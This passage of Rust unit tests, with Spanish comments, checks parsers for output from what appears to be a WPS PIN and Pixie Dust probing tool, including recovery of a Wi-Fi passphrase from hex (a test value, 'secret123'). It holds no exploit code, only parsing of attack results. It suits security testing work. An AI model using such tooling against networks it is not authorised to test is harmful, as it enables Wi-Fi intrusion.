        let none = "AIC_WPS_PROBE_RESULT assoc=Some(0) m4=true m6=true cred=false loop=exhausted pin_ok=none";
        let s = parse_wps_probe_result(none).expect("resultado");
        assert_eq!(s.pin_ok, None);
    }

    #[test]
    fn wps_probe_full_flow_and_credential_parsing() {
        let out = concat!(
            "AIC_WPS_PROBE_RESULT assoc=Some(0) identity=true m1=true m2=true pubr_len=192 ",
            "m3=true m4=true cfg_error=Some(0) eap_fail=false data_ap=3 ",
            "m5=true m6=true m7=true m8=true cred=true eap_success=true\n",
            "AIC_WPS_CRED ssid_hex=54657374 psk_hex=736563726574313233 auth=32 encr=8\n"
        );
        let s = parse_wps_probe_result(out).expect("resultado");
        assert!(s.m5 && s.m6 && s.m7 && s.m8 && s.cred && s.eap_success);
        let c = parse_wps_credential(out).expect("credencial");
        assert_eq!(c.ssid, "Test");
        assert_eq!(c.psk, "secret123");
        assert_eq!(c.psk_hex, "736563726574313233");
        assert_eq!(c.auth_type, 32);
        assert_eq!(c.encr_type, 8);

        // Sin línea AIC_WPS_CRED, o con hex/PSK inválida, no hay credencial.
        let only_summary = "AIC_WPS_CREDENTIAL ssid=\"Test\" psk=\"secret123\" psk_hex=736563726574313233 auth=32 encr=8";
        assert!(parse_wps_credential(only_summary).is_none());
        assert!(parse_wps_credential("AIC_WPS_CRED ssid_hex=5 psk_hex=736563726574313233").is_none());
        assert!(parse_wps_credential("AIC_WPS_CRED ssid_hex=54657374 psk_hex=zz").is_none());
        assert!(parse_wps_credential("AIC_WPS_CRED ssid_hex=54657374 psk_hex=").is_none());
    }

    #[test]
    fn wps_reg_result_parses_assoc_and_pixie_tokens() {
        // Salida real del worker 22/12 (assoc ya corregido a Some(0)).
        let ok = "AIC_WPS_REG_RESULT assoc=Some(0) m1=false m2=false m3=false m4=false m5=false m6=false m7=false pixie_pin=none pixie_none=sin_m7 inconclusive=Some(\"sin M7\") cancelled=false";
        let s = parse_wps_reg_result(ok).expect("resultado");
        assert_eq!(s.assoc, Some(0));
        assert!(!s.m1 && !s.m7 && !s.arg_error);
        assert_eq!(s.inconclusive.as_deref(), Some("sin M7"));

        let noassoc = "AIC_WPS_REG_RESULT assoc=None m1=false m2=false m3=false m4=false m5=false m6=false m7=false pixie_pin=none pixie_none=sin_m7 inconclusive=Some(\"sin M7\") cancelled=false";
        let s = parse_wps_reg_result(noassoc).expect("resultado");
        assert_eq!(s.assoc, None);

        let bad = "AIC_WPS_REG_RESULT error=arg_inv pin=123 ssid_len=0";
        assert!(parse_wps_reg_result(bad).expect("resultado").arg_error);
        assert!(parse_wps_reg_result("ruido sin resultado").is_none());
    }

    #[test]
    fn wps_progress_inconclusive_is_retry_not_stopped() {
        let first = parse_wps_progress_line("attempt=1 max=100 pin=******** outcome=inconcluso m4=false m6=false")
            .expect("linea");
        assert_eq!(first.retry, 0);
        let m = wps_progress_message(&first);
        assert!(m.contains("no se marca el PIN como incorrecto"), "{m}");
        assert!(m.contains("M2D, sin respuesta EAP o timeout"), "{m}");
        assert!(m.contains("decide si reintenta o se detiene"), "{m}");
        assert!(!m.contains("se reintenta el mismo PIN"), "{m}");

        let retry = parse_wps_progress_line("attempt=1 max=100 pin=******** outcome=inconcluso m4=false m6=false retry=2")
            .expect("linea");
        assert_eq!(retry.retry, 2);
        let m = wps_progress_message(&retry);
        assert!(m.contains("reintento 2 del mismo PIN"), "{m}");
        assert!(!m.contains("bucle detenido"), "{m}");

        // Un PIN crudo con digitos sigue rechazandose (siempre enmascarado).
        assert!(parse_wps_progress_line("attempt=1 max=100 pin=12345678 outcome=inconcluso").is_none());
    }
}

